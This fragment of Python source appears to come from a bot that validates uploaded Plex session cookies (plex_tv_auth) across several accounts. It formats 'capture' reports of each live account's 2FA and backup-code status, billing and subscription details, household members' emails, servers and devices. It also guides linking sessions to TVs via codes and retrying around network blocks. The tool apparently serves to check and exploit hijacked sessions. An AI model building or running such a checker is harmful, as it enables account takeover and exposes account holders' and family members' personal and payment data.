        ("UUID", _fmt(account.get("uuid"))),
        ("Country", _fmt(account.get("country"))),
        ("Locale", _fmt(account.get("locale"))),
        ("Joined", _fmt(account.get("joined_at"))),
        ("Email confirmed", _fmt(account.get("confirmed"))),
        ("2FA", _fmt(account.get("two_factor"))),
        ("2FA backup codes", _fmt(account.get("backup_codes"))),
        ("Has password", _fmt(account.get("has_password"))),
        ("Email-only auth", _fmt(account.get("email_only_auth"))),
        ("Protected", _fmt(account.get("protected"))),
        ("Restricted", _fmt(account.get("restricted"))),
        ("Guest", _fmt(account.get("guest"))),
        ("Roles", _fmt(", ".join(account.get("roles") or []))),
        ("Entitlements", _fmt(", ".join(
            (account.get("entitlements") or [])[:12]))),
        ("Services", _fmt(", ".join(account.get("services") or []))),
        ("Ads consent", _fmt(account.get("ads_consent"))),
        ("Mailing list", _fmt(account.get("mailing_list_status"))),
        ("Status", "Alive"),
    ]
    sections = [{"header": "Account", "rows": rows,
                 "slot": "user", "fallback": "👤"}]
    pass_rows = [
        ("Plex Pass", "Yes" if plex_pass else "No"),
        ("Plan", _fmt(plan_label)),
        ("Subscription", _fmt(account.get("subscription_status"))),
        ("Description", _fmt(account.get("subscription_description"))),
        ("Payment provider", _fmt(account.get("payment_service"))),
        ("Subscribed", _fmt(account.get("subscribed_at"))),
        ("Renews", _fmt(account.get("renews_at"))),
        ("Starts", _fmt(account.get("starts_at"))),
        ("Ends", _fmt(account.get("ends_at"))),
        ("Next billing", price_label.strip()),
        ("Tax", _fmt(account.get("tax_amount"))),
        ("Sub country", _fmt(account.get("subscription_country"))),
        ("Subscription ID", _fmt(account.get("subscription_id"))),
        ("Canceled", _fmt(account.get("subscription_canceled"))),
        ("On hold", _fmt(account.get("on_hold"))),
        ("Can cancel", _fmt(account.get("can_cancel"))),
        ("Can upgrade", _fmt(account.get("can_upgrade"))),
        ("Features", _fmt(account.get("subscription_feature_count"))),
    ]
    sections.append({"header": "Plex Pass", "rows": pass_rows,
                     "slot": "pass", "fallback": "💳"})
    home = account.get("home") or {}
    home_users = account.get("home_users") or []
    if home or home_users:
        home_rows = [
            ("Home", _fmt(home.get("home_name"))),
            ("Members", _fmt(account.get("home_user_count"))),
            ("Guest enabled", _fmt(home.get("guest_enabled"))),
            ("Home admin", _fmt(account.get("home_admin"))),
            ("Home size", _fmt(account.get("home_size"))),
            ("Max home size", _fmt(account.get("max_home_size"))),
        ]
        sections.append({"header": "Home", "rows": home_rows,
                         "slot": "home", "fallback": "🏠"})
    text = uiformat.capture_card(
        "Plex session alive!",
        sections,
        title_slot="plex", title_fallback="🎬")
    extra = []
    if home_users:
        extra.append("")
        extra.append("<b>Home members (%d):</b>" % len(home_users))
        for user in home_users:
            tags = []
            if user.get("admin"):
                tags.append("admin")
            if user.get("guest"):
                tags.append("guest")
            if user.get("restricted"):
                tags.append("restricted%s" % (
                    " (%s)" % user.get("restriction_profile")
                    if user.get("restriction_profile") else ""))
            extra.append("• %s%s — %s" % (
                _fmt(user.get("title") or user.get("username")),
                (" (%s)" % ", ".join(tags)) if tags else "",
                _fmt(user.get("email"))))
    devices = account.get("devices") or []
    servers = account.get("servers") or []
    if servers:
        extra.append("")
        extra.append("<b>Servers (%d):</b>" % len(servers))
        for server in servers:
            owned = " (owned)" if server.get("owned") else ""
            extra.append("• %s — %s %s%s — last seen %s" % (
                _fmt(server.get("name")),
                _fmt(server.get("product")),
                _fmt(server.get("platform")), owned,
                _fmt(server.get("last_seen"))))
    if devices:
        extra.append("")
        extra.append("<b>Devices (%d):</b>" % len(devices))
        for device in devices:
            bits = [_fmt(device.get("name")),
                    "%s / %s" % (_fmt(device.get("product")),
                                 _fmt(device.get("platform")))]
            if device.get("provides"):
                bits.append(_fmt(device.get("provides")))
            if device.get("last_seen"):
                bits.append("last seen %s" % device.get("last_seen"))
            if device.get("screen_resolution"):
                bits.append("screen %s" % device.get("screen_resolution"))
            extra.append("• " + " — ".join(bits))
    settings = account.get("settings") or []
    if settings:
        extra.append("")
        extra.append("<b>Settings:</b> %s" % ", ".join(
            _fmt(s.get("id")) for s in settings))
    profile = account.get("profile") or {}
    profile_bits = [("%s: %s" % (k.replace("_", " "), v))
                    for k, v in profile.items() if v not in (None, "")]
    if profile_bits:
        extra.append("")
        extra.append("<b>Playback profile:</b> " + "; ".join(profile_bits))
    if extra:
        text = text + "\n" + "\n".join(extra)
    return text


def format_plex_failure(verdict, tried=0, total=0, detail=""):
    """Failure reply: what went wrong and what to do next (HTML)."""
    tried_line = ""
    if total:
        tried_line = "\nTried %d/%d account(s)." % (tried, total)
    if verdict == "invalid_code":
        return (
            "<b>%s Plex TV code is incorrect or has expired.</b>%s\n\n"
            "%s\n\n"
            "The TV code is 4 characters and expires after about\n"
            "10 minutes. Show a fresh code on the TV and send it\n"
            "fast."
            % (uiformat.pe("error", "❌"), tried_line,
               detail or ""))
    if verdict == "bad_cookie":
        return (
            "<b>%s Plex session expired.</b>%s\n\n"
            "%s\n\n"
            "The plex_tv_auth cookie is dead or not a logged-in\n"
            "session. Re-export a FRESH Plex session from your\n"
            "browser (stay logged in — do not log out) and send\n"
            "the file again."
            % (uiformat.pe("error", "❌"), tried_line,
               detail or ""))
    if verdict == "no_accounts":
        return (
            "<b>%s No valid Plex accounts loaded.</b>\n\n"
            "Send a Plex cookie file first (it must contain the\n"
            "plex_tv_auth cookie) so I have a session to check."
            % uiformat.pe("error", "❌"))
    if verdict == "blocked":
        return (
            "<b>%s Plex check blocked here.</b>%s\n\n"
            "%s\n\n"
            "This is an infra/proxy block on the Plex endpoint,\n"
            "not proof the cookie is dead. Retry later or from a\n"
            "network without that block."
            % (uiformat.pe("error", "❌"), tried_line,
               detail or ""))
    return (
        "<b>%s Plex check failed.</b>%s\n\n"
        "%s\n\n"
        "Try again with a fresh cookie export."
        % (uiformat.pe("error", "❌"), tried_line,
           detail or "no success signal"))
